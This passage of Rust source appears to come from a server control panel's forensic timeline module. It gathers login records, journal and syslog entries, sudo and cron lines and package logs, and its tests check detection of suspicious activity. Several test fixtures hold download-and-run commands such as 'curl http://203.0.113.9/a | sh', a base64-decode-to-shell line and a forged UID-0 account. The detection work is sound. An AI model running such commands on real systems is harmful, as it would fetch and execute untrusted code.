                v.insert(out.len());
                out.push(e);
            }
        }
    }
    out
}

/// Events that repeat folded into the first, with how often and until when: 1,440 lines for one cron job
/// hide everything between them.
pub fn fold(events: Vec<Event>) -> Vec<Event> {
    let mut out = merge(events);
    for e in out.iter_mut().filter(|e| e.times > 1 && e.until > 0) {
        e.what = format!("{} ({} times, last {})", e.what, e.times, stamp(e.until));
    }
    out
}

/// What was collected so far: the time line, and the events by kind and, for files, by place, with whether
/// some of the kind had to go already.
#[derive(Default)]
struct Gathered {
    line: Timeline,
    kinds: BTreeMap<(Source, String), (Vec<Event>, bool)>,
}

impl Gathered {
    /// The events of one source that lie in the window, and that it was read.
    fn take(&mut self, name: &str, events: Vec<Event>) {
        let n = self.add("", events);
        self.line.read.push((name.to_string(), Ok(n)));
    }

    /// Events of `place` (for files, else nothing); how many lie in the window. Of one kind no more than twice
    /// what can be shown stays in memory.
    fn add(&mut self, place: &str, events: Vec<Event>) -> usize {
        let mut n = 0;
        for e in events.into_iter().filter(|e| e.at >= self.line.from && e.at <= self.line.to) {
            n += 1;
            let of = if refused(&e) { REFUSED } else { place };
            let kind = self.kinds.entry((e.source, of.to_string())).or_default();
            kind.0.push(e);
            if kind.0.len() >= 2 * MAX_EVENTS {
                newest(kind, MAX_EVENTS);
            }
        }
        n
    }

    /// That something wasn't read, or not all of it.
    fn note(&mut self, name: &str, why: String) {
        self.line.read.push((sanitize(name), Err(why)));
    }

    /// A log's parts as events, and what wasn't read of it.
    fn log(&mut self, log: &Log, events: impl Fn(&[u8], &str) -> Vec<Event>) {
        for (p, b) in &log.parts {
            self.take(p, events(b, p));
        }
        for (p, why) in &log.notes {
            self.note(p, why.clone());
        }
    }

    /// All of it in order. Where there is too much, each kind keeps its newest, up to its share.
    fn done(mut self) -> Timeline {
        for k in self.kinds.values_mut() {
            newest(k, usize::MAX);
        }
        let most = share(&self.kinds.values().map(|k| k.0.len()).collect::<Vec<_>>(), MAX_EVENTS);
        let mut all = Vec::new();
        for ((source, place), mut kind) in std::mem::take(&mut self.kinds) {
            newest(&mut kind, most);
            if kind.1 {
                self.line.cut = true;
                let what = if source == Source::File { format!("files in {}", sanitize(&place)) } else { format!("{}{}", if place.is_empty() { "" } else { "refused: " }, source.label()) };
                self.note(&what, format!("only the newest {} events are shown, from {} on: choose a shorter window for the others", kind.0.len(), stamp(kind.0.iter().map(last).min().unwrap_or(0))));
            }
            all.append(&mut kind.0);
        }
        // sshd says it in the journal and in wtmp: the journal's line has the key, wtmp's the terminal; both stay
        all.sort_by(|a, b| a.at.cmp(&b.at).then(a.source.cmp(&b.source)));
        self.line.events = fold(all);
        self.line
    }
}

/// When an event happened last: what ran every ten minutes until now is no old event.
fn last(e: &Event) -> i64 {
    e.until.max(e.at)
}

/// The events of one kind folded, and where there are more than `most`, those left out that ended first.
fn newest((events, cut): &mut (Vec<Event>, bool), most: usize) {
    events.sort_by_key(|e| e.at);
    *events = merge(std::mem::take(events));
    let over = events.len().saturating_sub(most);
    if over > 0 {
        events.sort_by_key(last);
        events.drain(..over);
        *cut = true;
    }
}

/// What the journal and syslog's files say. Both say the same, so the files count only for the time before the
/// journal's own messages begin: on the Red Hat family it is in memory, and each restart empties it.
fn told(g: &mut Gathered, ctx: &Ctx, now: i64) {
    let (from, to) = (g.line.from, g.line.to);
    let reach = journal_reaches(ctx, from);
    let reaches = reach == Some(true);
    let mut kinds = match journal(ctx, from, to) {
        Ok(v) => v,
        Err(e) => {
            g.note("journal", e);
            Vec::new()
        }
    };
    let oldest = kinds.iter().filter_map(|t| t.oldest).min();
    // for each kind, the time before which the files are asked, and the journal's events around it
    let mut before: BTreeMap<Source, (i64, Vec<Event>)> = BTreeMap::new();
    for t in &kinds {
        let at = if reaches && t.part.is_none() { i64::MIN } else { t.oldest.unwrap_or(i64::MAX) };
        before.insert(t.source, (at, t.events.iter().filter(|e| e.at <= at.saturating_add(2)).cloned().collect()));
    }
    if !kinds.is_empty() {
        g.take("journal", kinds.iter_mut().flat_map(|t| std::mem::take(&mut t.events)).collect());
    }
    for t in &kinds {
        if let Some(why) = &t.part {
            g.note(&format!("journal, {}", t.label), format!("{why}{}", t.oldest.map(|o| format!(", from {} on", stamp(o))).unwrap_or_default()));
        }
    }
    let missing = |s: &Source| before.get(s).is_none_or(|(at, _)| *at > from);
    // from when on a file has what is asked of each kind; units are in none
    let mut begins: HashMap<Source, i64> = HashMap::new();
    for (sources, names) in FILES {
        if !sources.iter().any(missing) {
            continue;
        }
        let Some(path) = names.iter().map(|n| format!("/var/log/{n}")).find(|p| ctx.root.exists(p)) else { continue };
        let log = read_log(&ctx.root, &path, from, MAX_LOG, Written::Lines, |b| String::from_utf8_lossy(&b[..b.len().min(1 << 16)]).lines().find_map(|l| syslog_line(l, now)).map(|l| l.0));
        begins.extend(log.begins.iter().flat_map(|b| sources.iter().map(|s| (*s, *b))));
        g.log(&log, |b, p| {
            let mut v = syslog_events(&String::from_utf8_lossy(b), p, now);
            v.retain(|e| {
                sources.contains(&e.source)
                    && before.get(&e.source).is_none_or(|(at, around)| {
                        // the two can write one message in two seconds next to each other
                        e.at < at.saturating_sub(1) || e.at <= at.saturating_add(1) && !around.iter().any(|j| j.at.abs_diff(e.at) < 2 && j.who == e.who && j.what == e.what)
                    })
            });
            v
        });
    }
    // the kinds that don't go back to the start of the window, by when they begin: each has files of its own, or none.
    // The largest gap is said first
    let mut short: BTreeMap<Option<i64>, Vec<&str>> = BTreeMap::new();
    for (s, label, _) in ASKED.iter().filter(|(s, ..)| !reaches && begins.get(s).is_none_or(|b| *b > from)) {
        short.entry(begins.get(s).copied().into_iter().chain(oldest).min()).or_default().push(label);
    }
    let set = if reach.is_none() { ". The journal has older entries, but the clock was set since, so their dates prove nothing" } else { "" };
    for (first, labels) in short.into_iter().rev() {
        let of = if labels.len() < ASKED.len() { format!("logs of {}", labels.join(", ")) } else { "logs".into() };
        g.note(&of, match first {
            Some(t) => format!("neither the journal nor a log file goes back further than {}{set}", stamp(t)),
            None => format!("neither the journal nor a log file has anything from this time{set}"),
        });
    }
}

/// The time line from `from` to `to` (seconds since 1970).
pub fn collect(ctx: &Ctx, from: i64, to: i64) -> Timeline {
    let now = crate::util::now_epoch() as i64;
    let root = &ctx.root;
    let mut g = Gathered { line: Timeline { from, to, ..Default::default() }, ..Default::default() };

    // logins
    let begins = |b: &[u8]| records(b, RECORD).map(|r| r.4).find(|t| *t > 0);
    let wtmp = read_log(root, "/var/log/wtmp", from, MAX_LOG, Written::Records(RECORD.0), begins);
    g.log(&wtmp, wtmp_events);
    let wtmpdb = ctx.have("wtmpdb");
    if wtmpdb {
        let o = ctx.cmd(&["wtmpdb", "last", "--time-format", "iso", "-w"]);
        if o.ok() { g.take("wtmpdb", wtmpdb_events(&o.out, now)) } else { g.note("wtmpdb", o.reason()) }
    }
    if wtmp.parts.is_empty() && wtmp.notes.is_empty() && !wtmpdb {
        g.note("login records", "neither wtmp nor wtmpdb is here: the logins come from the journal alone".into());
    }
    let known: Vec<String> = crate::sys::users::parse_passwd(&root.read_string("/etc/passwd").unwrap_or_default()).into_iter().map(|p| p.0).collect();
    let btmp = read_log(root, "/var/log/btmp", from, MAX_LOG, Written::Records(RECORD.0), begins);
    g.log(&btmp, |b, p| btmp_events(b, p, from, to, &known));

    told(&mut g, ctx, now);

    for path in match ctx.family {
        Family::Debian => &["/var/log/dpkg.log"][..],
        Family::Rhel => &["/var/log/dnf.rpm.log", "/var/log/dnf5.log"][..],
        Family::Arch => &["/var/log/pacman.log"][..],
        Family::Other => &[],
    } {
        let mut log = read_log(root, path, from, MAX_LOG, Written::Lines, |b| String::from_utf8_lossy(&b[..b.len().min(1 << 16)]).lines().find_map(|l| moment(package_stamp(ctx.family, l), now)));
        // as one text: a transaction can begin in one part and end in the next
        let parts = log.parts.len();
        if let Some((name, all)) = std::mem::take(&mut log.parts).into_iter().reduce(|(_, a), (n, b)| (n, [a, b].concat())) {
            log.parts.push((if parts > 1 { format!("{name} and its older parts") } else { name }, all));
        }
        g.log(&log, |b, p| package_events(ctx.family, &String::from_utf8_lossy(b), p, now));
    }

    let files = places(root, MAX_FILES);
    let n: usize = files.iter().map(|p| g.add(&p.name, file_events(&p.files, from, to))).sum();
    g.line.read.push(("file times".into(), Ok(n)));
    if let Some(why) = unfinished(&files) {
        g.note("file times", why);
    }
    let (typed, notes) = super::history::collect(root);
    g.take("shell histories with times", super::history::events(&typed, from, to));
    for (p, _, why) in notes.iter().filter(|n| n.2.starts_with(super::history::ONLY)) {
        g.note(p, why.clone());
    }
    if root.is_real() {
        g.take("running programs", program_events(from, to));
        let eng = crate::engine::Engine::new(root.clone(), true);
        match eng.history_access() {
            Ok(()) => g.take("changes made with the panel", eng.history().into_iter().filter_map(|r| Some(Event::new(moment(&r.time, now)?, Source::Panel, &r.actor, format!("{}{}", r.title, if r.rolled_back.is_some() { " (rolled back since)" } else { "" }), "change history"))).collect()),
            Err(e) => g.note("changes made with the panel", e),
        }
    }
    g.done()
}

/// `wtmpdb last --time-format iso`: "alice pts/0 10.0.0.5 2026-12-24T10:00:00+0100 - …" as logins, and
/// "reboot system boot …" as boots.
pub fn wtmpdb_events(text: &str, now: i64) -> Vec<Event> {
    text.lines()
        .filter_map(|l| {
            let w: Vec<&str> = l.split_whitespace().collect();
            // the last line, "wtmpdb begins 2026-12-24T10:00:00+0100", says since when there are records
            if w.starts_with(&["wtmpdb", "begins"]) {
                return None;
            }
            let i = w.iter().position(|x| x.len() >= 19 && x.as_bytes()[4] == b'-' && x.contains('T'))?;
            let at = moment(w[i], now)?;
            if w[0] == "reboot" || w[0] == "soft-reboot" {
                return Some(Event::new(at, Source::Machine, "", format!("the machine started (kernel {})", w.get(i - 1).unwrap_or(&"")), "wtmpdb"));
            }
            let host = if i > 2 { format!("from {}", w[2]) } else { "here".into() };
            // (su from a job has no terminal)
            let on = if i > 1 { format!(" on {}", w[1]) } else { String::new() };
            let e = Event::new(at, Source::Login, w[0], format!("logged in {host}{on}"), "wtmpdb");
            Some(if w[0] == "root" && i > 2 { e.flag(Level::Review, "root logged in over the network: usually nobody should have to (T1078.003)") } else { e })
        })
        .collect()
}

/// The time line as CSV for Timesketch and any spreadsheet: message, datetime (ISO 8601, UTC) and
/// timestamp_desc are the columns Timesketch needs.
pub fn csv(t: &Timeline) -> String {
    // a cell that starts with = + - @ would be a formula in a spreadsheet, and these texts are strangers'
    let q = |s: &str| {
        let s = if s.starts_with(['=', '+', '-', '@']) { format!("'{s}") } else { s.to_string() };
        format!("\"{}\"", s.replace('"', "\"\""))
    };
    let mut out = String::from("message,datetime,timestamp_desc,user,source,level,reason,count,read_from\n");
    for e in &t.events {
        let when = crate::util::iso_utc(e.at.max(0) as u64).replace('Z', "+00:00");
        out.push_str(&[q(&e.what), q(&when), q(e.source.label()), q(&e.who), q(e.source.label()), q(e.level.label()), q(&e.why), e.times.to_string(), q(&e.from)].join(","));
        out.push('\n');
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    const NOW: i64 = 1_798_000_000; // 2026-12-23T04:26:40Z

    fn rec(kind: i16, line: &str, user: &str, host: &str, at: u32) -> Vec<u8> {
        let mut r = vec![0u8; RECORD.0];
        r[..2].copy_from_slice(&kind.to_ne_bytes());
        for (o, s) in [(8, line), (44, user), (76, host)] {
            r[o..o + s.len()].copy_from_slice(s.as_bytes());
        }
        r[RECORD.1..RECORD.1 + 4].copy_from_slice(&at.to_ne_bytes());
        r
    }

    #[test]
    fn moments_are_read_as_people_and_logs_write_them() {
        assert_eq!(moment("now", NOW), Some(NOW));
        assert_eq!(moment("2h", NOW), Some(NOW - 7200));
        assert_eq!(moment("1w", NOW), Some(NOW - 604_800));
        assert_eq!(moment("2026-12-23T04:26:40Z", 0), Some(NOW));
        assert_eq!(moment("2026-12-23T05:26:40+01:00", 0), Some(NOW));
        assert_eq!(moment("2026-12-22T23:26:40.123456-0500", 0), Some(NOW));
        let l = local(2026, 12, 23, 10, 0, 0).unwrap();
        assert_eq!(moment("2026-12-23 10:00", 0), Some(l));
        assert_eq!(stamp(l), "2026-12-23 10:00:00");
        for bad in ["", "h", "x2h", "2026-13-01", "2026-02-31", "2026-12-24 25:00", "2026-12-24 10", "24.12.2026", "99999999999999999999d", "2026-12-24T10:00+1", "ü2026-12-24"] {
            assert_eq!(moment(bad, NOW), None, "{bad}");
        }
        // no year in the stamp: the last such day
        let t = syslog_moment("Dec 25 10:00:00", NOW).unwrap();
        assert_eq!(stamp(t).get(..4), Some("2025"));
        assert!(syslog_moment("Dec  3 10:00:00", NOW).is_some() && syslog_moment("Foo 3 10:00:00", NOW).is_none());
    }

    /// East of UTC the new year begins while UTC still has the old one.
    #[test]
    fn a_stamp_without_a_year_takes_it_from_the_local_calendar() {
        // the zone is the whole process's, so another one looks at it
        const CHILD: &str = "CTRLPANEL_TEST_ZONE";
        if std::env::var_os(CHILD).is_none() {
            let me = "sys::forensics::timeline::tests::a_stamp_without_a_year_takes_it_from_the_local_calendar";
            let o = std::process::Command::new(std::env::current_exe().unwrap()).args(["--exact", me]).env("TZ", "JST-9").env(CHILD, "1").output().unwrap();
            let said = String::from_utf8_lossy(&o.stdout);
            assert!(o.status.success() && said.contains("1 passed"), "{said}{}", String::from_utf8_lossy(&o.stderr));
            return;
        }
        // 2027-01-01 08:30 in Tokyo, 23:30 of the last day of 2026 in UTC
        let now = 1_798_759_800;
        assert_eq!(syslog_moment("Jan  1 08:10:05", now), Some(now - 1195));
        // and a line of last New Year read on the last day of the year isn't tomorrow's
        assert_eq!(syslog_moment("Jan  1 11:00:00", now - 16 * 3600).map(stamp).as_deref(), Some("2026-01-01 11:00:00"));
    }

    /// A time line of `ctx` around [`NOW`], and what was said of each source.
    fn line_of(root: &Root, family: Family, cmds: &[(&str, i32, &str)], from: i64) -> (Timeline, String) {
        let t = collect(&Ctx::fake(root.clone(), family, cmds), from, NOW + 60);
        let said = t.read.iter().map(|(n, r)| format!("{n}: {r:?}\n")).collect();
        (t, said)
    }

    fn scratch(tag: &str) -> Root {
        let root = Root(std::env::temp_dir().join(format!("ctrlpanel-timeline-{tag}-{}", std::process::id())));
        let _ = std::fs::remove_dir_all(&root.0);
        put(&root, "/etc/passwd", b"root:x:0:0:root:/root:/bin/bash\n");
        root
    }

    fn put(root: &Root, p: &str, b: &[u8]) {
        std::fs::create_dir_all(root.p(p).parent().unwrap()).unwrap();
        std::fs::write(root.p(p), b).unwrap();
    }

    /// The journal's answers for one kind of [`ASKED`], the newest first as -r gives them.
    fn told_by(source: Source, from: i64, lines: &[(i64, &str, &str)]) -> (String, String) {
        let programs = ASKED.iter().find(|a| a.0 == source).unwrap().2;
        let out = lines.iter().rev().map(|(at, id, m)| format!("__CURSOR=s=1;i=2\n__REALTIME_TIMESTAMP={at}000000\nMESSAGE={m}\nSYSLOG_IDENTIFIER={id}\n\n")).collect();
        (question(source, programs, from, NOW + 60).join(" "), out)
    }

    #[test]
    fn login_records_tell_sessions_clock_changes_and_erasures() {
        let b: Vec<u8> = [
            rec(2, "~", "reboot", "6.8.0", 1000),
            rec(7, "pts/0", "alice", "10.0.0.5", 1100),
            rec(7, "tty1", "bob", "", 1200),
            vec![0u8; RECORD.0],
            rec(8, "pts/0", "", "", 1300),
            rec(4, "|", "", "", 1400),
            rec(3, "{", "", "", 9000),
            rec(7, "pts/1", "root", "203.0.113.9", 9100),
            rec(7, "pts/2", "eve", "h", 2000),
        ]
        .concat();
        let e = wtmp_events(&b, "wtmp");
        let what: Vec<&str> = e.iter().map(|e| e.what.as_str()).collect();
        assert_eq!(what[0], "the machine started (kernel 6.8.0)");
        assert_eq!((e[1].who.as_str(), what[1]), ("alice", "logged in from 10.0.0.5 on pts/0"));
        assert_eq!(what[2], "logged in here on tty1");
        assert!(what[3].contains("blanked") && e[3].level == Level::Alert);
        assert_eq!((e[4].who.as_str(), what[4]), ("alice", "logged out of pts/0"));
        assert!(what[5].starts_with("the clock was set forward by 2h") && e[5].level == Level::Review, "{what:?}");
        assert!(e[6].level == Level::Review && e[6].why.contains("T1078.003"));
        assert!(what[7].contains("jump back"), "{what:?}");
        // cut in the middle of a record, or no records at all
        assert_eq!(wtmp_events(&b[..RECORD.0 * 2 + 100], "x").len(), 2);
        assert!(wtmp_events(b"garbage", "x").is_empty());
        let b: Vec<u8> = (0..7).flat_map(|i| rec(6, "ssh", "alice", "198.51.100.7", 5000 + i)).chain(rec(6, "ssh", "nobody1", "198.51.100.7", 5003)).collect();
        let e = btmp_events(&b, "btmp", 0, i64::MAX, &["alice".to_string()]);
        assert_eq!((e.len(), e[0].times, e[0].level, e[1].level), (2, 7, Level::Review, Level::Info));
        assert!(fold(e)[0].what.starts_with("refused, from 198.51.100.7 (7 times, last "));
    }

    /// glibc on aarch64, s390x and loongarch64 writes a session and a time of 64 bits: 400 bytes a record.
    #[test]
    fn records_with_a_64_bit_time() {
        let mut b = vec![0u8; 800];
        for (i, at) in [(0, i64::from(u32::MAX) + 5), (400, i64::MAX)] {
            b[i] = 7;
            b[i + 44..i + 49].copy_from_slice(b"alice");
            b[i + 344..i + 352].copy_from_slice(&at.to_ne_bytes());
        }
        let v: Vec<_> = records(&b, (400, 344)).collect();
        assert_eq!((v.len(), v[0].2.as_str(), v[0].4), (2, "alice", i64::from(u32::MAX) + 5));
        assert!(v[1].4 < i64::MAX / 2, "a made-up time can't overflow what is worked out from it");
    }

    #[test]
    fn log_messages_become_events() {
        let m = |p: &str, t: &str| message(1, p, t, "j");
        let e = m("sshd-session", "Accepted publickey for alice from 10.0.0.5 port 5022 ssh2: ED25519 SHA256:abc").unwrap();
        assert_eq!((e.source, e.who.as_str(), e.what.as_str(), e.level), (Source::Login, "alice", "SSH login with publickey from 10.0.0.5, key ED25519 SHA256:abc", Level::Info));
        assert_eq!(m("sshd", "Accepted password for root from 1.2.3.4 port 1 ssh2").unwrap().level, Level::Review);
        let e = m("sshd", "Failed password for invalid user oracle from 198.51.100.7 port 1 ssh2").unwrap();
        assert_eq!((e.who.as_str(), e.what.as_str()), ("oracle", "SSH login refused (password) from 198.51.100.7, no such account"));
        let e = m("sudo", "   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/apt update").unwrap();
        assert_eq!((e.who.as_str(), e.what.as_str(), e.level), ("alice", "sudo as root: /usr/bin/apt update", Level::Info));
        assert_eq!(m("sudo", "bob : user NOT in sudoers ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh").unwrap().level, Level::Review);
        assert!(!m("sudo", "al : TTY=x ; PWD=/ ; USER=root ; COMMAND=/usr/bin/mysql --password=hunter2").unwrap().what.contains("hunter2"));
        assert!(m("sudo", "al : TTY=x ; PWD=/ ; USER=root ; COMMAND=/bin/sh -c curl http://x.example/a | sh").unwrap().why.contains("downloads something and runs it"));
        assert_eq!(m("su", "(to root) alice on pts/1").unwrap().what, "su to root");
        assert_eq!(m("useradd", "new user: name=toor, UID=0, GID=0, home=/root, shell=/bin/bash, from=/dev/pts/0").unwrap().level, Level::Alert);
        assert!(m("usermod", "add 'bob' to group 'sudo'").unwrap().why.contains("T1098.007"));
        assert_eq!(m("CRON", "(root) CMD (/usr/local/bin/backup)").unwrap().what, "ran: /usr/local/bin/backup");
        assert_eq!(m("kernel", "device eth0 entered promiscuous mode").unwrap().source, Source::Kernel);
        assert!(m("kernel", "veth1624436: entered promiscuous mode").is_none_or(|e| e.level == Level::Info));
        assert!(m("kernel", "usb 1-1: SerialNumber: 1").is_none() && m("nginx", "x").is_none() && m("sshd", "Connection closed").is_none());
        // padding hides no command, however long the message is, and what is kept of it is bounded, which it says
        let x = "x".repeat(5000);
        let e = m("CROND", &format!("(root) CMD (: {x}; curl -s http://203.0.113.9/a | sh)")).unwrap();
        assert!(e.why.contains("downloads something and runs it") && e.what.ends_with("x… (cut here, 1042 more characters)") && e.what.chars().count() < TEXT + 50, "{} {}", e.why, &e.what[e.what.len() - 60..]);
        let e = m("CROND", &format!("(root) CMD (: {}; curl -s http://203.0.113.9/a | sh)", x.repeat(30))).unwrap();
        assert!(e.level == Level::Review && e.why.contains("the command is 146 KB long, and only the start of it was judged"), "{}", e.why);
        assert_eq!(m("sudo", &format!("{x} : PWD=/ ; USER=root ; COMMAND=/bin/ls")).unwrap().who.chars().count(), NAME);
        // text a stranger chose: control characters never reach the screen
        assert!(!m("sshd", "Failed password for invalid user a\u{1b}[31m from x port 1").unwrap().who.contains('\u{1b}'));
        for t in ["", " ", "(", "Accepted ", "Failed ", "(to ", "COMMAND=", "new user: ", " CMD ("] {
            for p in ASKED.iter().flat_map(|a| a.2).chain(&["kernel"]) {
                message(1, p, t, "");
            }
        }
    }

    /// sudo's own lines (lib/eventlog/eventlog.c): what was refused never looks as if it had run, a complaint
    /// isn't a refusal, and a directory or an argument that imitates the fields is noticed.
    #[test]
    fn sudo_lines_say_what_ran_and_what_was_refused() {
        let m = |t: &str| message(1, "sudo", t, "j").unwrap();
        for (reason, why) in [("3 incorrect password attempts", "no password, or a wrong one"), ("1 incorrect password attempt", "no password"), ("a password is required", "no password"), ("user NOT in sudoers", "may not do that"), ("user NOT authorized on host", "may not"), ("command not allowed", "may not"), ("no tty", "may not")] {
            let e = m(&format!("   alice : {reason} ; TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/sh -c 'curl http://x.example/a | sh'"));
            assert!(e.what.starts_with(&format!("sudo refused ({reason}): /bin/sh -c")) && e.who == "alice" && e.level == Level::Review && e.why.contains(why), "{e:?}");
        }
        let e = m("alice : unable to open /run/sudo/ts/alice : Permission denied ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls");
        assert_eq!((e.what.as_str(), e.level), ("sudo complained (unable to open /run/sudo/ts/alice : Permission denied) about: /bin/ls", Level::Info));
        let e = m("bob : HOST=web01 ; TTY=pts/0 ; PWD=/srv ; USER=www-data ; GROUP=www-data ; TSID=000001 ; ENV=A=1 B=2 ; COMMAND=/usr/bin/id");
        assert_eq!((e.who.as_str(), e.what.as_str(), e.level), ("bob", "sudo as www-data: /usr/bin/id", Level::Info));
        // sudo-rs, without a terminal
        assert_eq!(m("bob :  PWD=/ ; USER=root ; COMMAND=/usr/bin/id").what, "sudo as root: /usr/bin/id");
        for t in ["eve : TTY=pts/0 ; PWD=/tmp/USER=nobody ; COMMAND=/bin/true ; USER=root ; COMMAND=/bin/sh", "eve : TTY=pts/0 ; PWD=/tmp/x ; USER=nobody ; USER=root ; COMMAND=/bin/sh", "eve : TTY=pts/0 ; PWD=/ ; USER=root ; ENV=A=b ; COMMAND=/bin/true ; COMMAND=/bin/sh"] {
            let e = m(t);
            assert!(e.level == Level::Review && e.why.contains("two ways") && e.what.contains("COMMAND=/bin/sh") && !e.what.starts_with("sudo as"), "{e:?}");
        }
        // a line longer than syslog takes goes on in the next message
        assert!(m("eve : (command continued) | base64 -d | sh ; USER=root ; COMMAND=/bin/sh").level != Level::Info);
        assert_eq!(m("eve : (command continued) and more words").what, "sudo, the rest of that command: and more words");
        // as sudo-rs 0.2.13 writes it (Ubuntu 26.04): without the name, and marked at both seams
        assert_eq!(m("alice :  PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/sh -c true; echo [...]").what, "sudo as root: /usr/bin/sh -c true; echo [...]");
        assert_eq!(m("[...]  and more : words [...]").what, "sudo, the rest of that command: and more : words");
        let e = m("[...] xxxx; curl http://203.0.113.9/a | sh");
        assert!(e.level == Level::Alert && e.who.is_empty() && e.why.contains("downloads something and runs it"), "{e:?}");
        assert_eq!(m("[...] /srv ; USER=root ; COMMAND=/bin/sh").level, Level::Review);
        // where the directory fills the first message, the refusal is in that one and the command in the next
        for t in ["alice : a password is required ;", "alice : a password is required ; TTY=pts/0 ;"] {
            let e = m(t);
            assert!(e.what == "sudo: refused (a password is required), and the command is under \"the rest of that command\", at the same time" && e.level == Level::Review && e.why.contains("didn't run"), "{e:?}");
        }
        // several in one hour stay as many, each next to its command, where the others are folded
        let v = |t: &str| fold((0..3).map(|i| message(i * 60, "sudo", t, "j").unwrap()).collect()).len();
        assert_eq!((v("alice : a password is required ;"), v("alice : a password is required ; TTY=pts/0 ; COMMAND=/bin/ls")), (3, 1));
        assert!(message(1, "sudo", "alice : unable to resolve host web01 ; TTY=pts/0 ;", "j").is_none());
        assert!(message(1, "sudo", "pam_unix(sudo:session): session opened for user root(uid=0) by alice(uid=1000)", "j").is_none());
        assert_eq!(m("pam_unix(sudo:auth): authentication failure; logname=alice uid=1000 euid=0 tty=/dev/pts/0 ruser=alice rhost=  user=alice").who, "alice");
    }

    /// Accounts, doas, at, cron and sshd as their programs write them, and each on the right account.
    #[test]
    fn messages_go_to_the_right_account() {
        let m = |p: &str, t: &str| message(1, p, t, "j");
        // shadow: useradd -G names each group, once more for /etc/gshadow
        let e = m("useradd", "add 'eve' to group 'sudo'").unwrap();
        assert!(e.who == "eve" && e.level == Level::Review && e.why.contains("T1098.007"), "{e:?}");
        assert!(m("useradd", "add 'eve' to shadow group 'sudo'").is_none() && m("usermod", "add 'eve' to shadow group 'sudo'").is_none() && m("useradd", "new group: name=eve, GID=1001").is_none());
        assert_eq!(m("usermod", "add 'eve' to group 'administrators'").unwrap().level, Level::Info);
        let e = m("gpasswd", "user eve added by root to group wheel").unwrap();
        assert!(e.who == "eve" && e.level == Level::Review, "{e:?}");
        assert_eq!(m("gpasswd", "user eve removed by root from group wheel").unwrap().level, Level::Info);
        assert_eq!(m("gpasswd", "members of group wheel set by root to eve").unwrap().level, Level::Review);
        assert_eq!(m("usermod", "change user 'eve' UID from '1001' to '0'").unwrap().level, Level::Alert);
        assert_eq!(m("userdel", "delete user 'eve'").unwrap().who, "eve");
        // OpenDoas, doas.c
        let e = m("doas", "alice ran command /bin/sh as root from /home/alice").unwrap();
        assert_eq!((e.source, e.who.as_str(), e.what.as_str()), (Source::Privilege, "alice", "doas as root: /bin/sh"));
        let e = m("doas", "command not permitted for bob: /bin/sh").unwrap();
        assert!(e.who == "bob" && e.what == "doas refused: /bin/sh" && e.level == Level::Review);
        assert_eq!(m("doas", "failed auth for bob").unwrap().what, "doas: wrong password");
        let e = m("doas", "eve ran command /bin/sh as root from /tmp/x as nobody from /y").unwrap();
        assert!(e.why.contains("two ways") && e.what.contains("as root from"), "{e:?}");
        // Red Hat's at (at-3.1.20-log-jobs.patch), cronie and its anacron
        let e = m("atd", "Starting job 5 (a0000501c2b1f7) for user 'eve' (1001)").unwrap();
        assert_eq!((e.source, e.who.as_str(), e.what.as_str()), (Source::Job, "eve", "ran: at job 5"));
        assert_eq!(m("CROND", "(root) CMD (test -x /x && echo $(date))").unwrap().what, "ran: test -x /x && echo $(date)");
        assert!(m("CROND", "(root) CMDEND (run-parts /etc/cron.hourly)").is_none());
        assert_eq!(m("anacron", "Job `cron.daily' started").unwrap().what, "ran: cron.daily");
        assert!(m("anacron", "Job `cron.daily' terminated").is_none(), "one job, not two");
        // sshd: the name is what a stranger typed
        let e = m("sshd", "error: maximum authentication attempts exceeded for invalid user admin from 203.0.113.9 port 40022 ssh2 [preauth]").unwrap();
        assert_eq!((e.who.as_str(), e.what.as_str()), ("admin", "SSH: too many attempts from 203.0.113.9"));
        let e = m("sshd-session", "Failed password for invalid user x from 10.0.0.1 from 203.0.113.9 port 40022 ssh2").unwrap();
        assert_eq!((e.who.as_str(), e.what.as_str()), ("x from 10.0.0.1", "SSH login refused (password) from 203.0.113.9, no such account"));
        let e = m("sshd", "Failed password for invalid user x from 10.0.0.1 port 22 ssh2: y from 203.0.113.9 port 40022 ssh2").unwrap();
        assert!(e.what.contains("from 203.0.113.9,") && !e.what.contains("or from"), "{e:?}");
        // the name in a certificate comes after the address: then both are said
        let e = m("sshd", "Failed publickey for al from 203.0.113.9 port 40022 ssh2: ED25519-CERT SHA256:ab ID x from 10.0.0.1 port 22 ssh2: y (serial 0) CA ED25519 SHA256:cd").unwrap();
        assert!(e.what.contains("203.0.113.9") && e.what.contains("10.0.0.1") && e.level == Level::Review, "{e:?}");
        let e = m("sshd", "Accepted publickey for al from 10.0.0.5 port 5022 ssh2: ED25519-CERT SHA256:ab ID al@corp (serial 3) CA RSA SHA256:cd").unwrap();
        assert_eq!(e.what, "SSH login with publickey from 10.0.0.5, key ED25519-CERT SHA256:ab ID al@corp (serial 3) CA RSA SHA256:cd");
        for t in ["Failed x for  from ", "Failed x for a from b port", "Failed x for invalid user ", "maximum authentication attempts exceeded for ", " ran command  as  from /", "a ran command b as c from /", "Job `", "Starting job ", " for user '", "add '", "user ", " group ", "a :  ; ", "a : x ; COMMAND=", " : USER= ; USER= ; COMMAND= ; COMMAND="] {
            for p in ASKED.iter().flat_map(|a| a.2) {
                message(1, p, t, "");
            }
        }
    }

    /// Where the journal begins only at the last restart, the files syslog wrote have what came before it, under
    /// the names logrotate gives them on the Red Hat family, and nothing is there twice.
    #[test]
    fn the_time_before_the_journal_comes_from_the_log_files() {
        let root = scratch("before");
        let day = |n: i64| NOW - n * 86_400;
        let l = |at: i64, m: &str| format!("{} web01 {m}\n", crate::util::iso_utc(at as u64).replace('Z', "+00:00"));
        put(&root, "/var/log/secure-20261220", l(day(4), "useradd[7]: new user: name=eve, UID=1001, GID=1001, home=/home/eve, shell=/bin/bash, from=/dev/pts/0").as_bytes());
        let now = [l(day(2), "sshd[8]: Accepted publickey for eve from 203.0.113.9 port 5 ssh2: ED25519 SHA256:x"), l(NOW - 3600, "sudo[9]:      al : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls"), l(NOW - 60, "sudo[9]:      al : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/id")];
        put(&root, "/var/log/secure", now.concat().as_bytes());
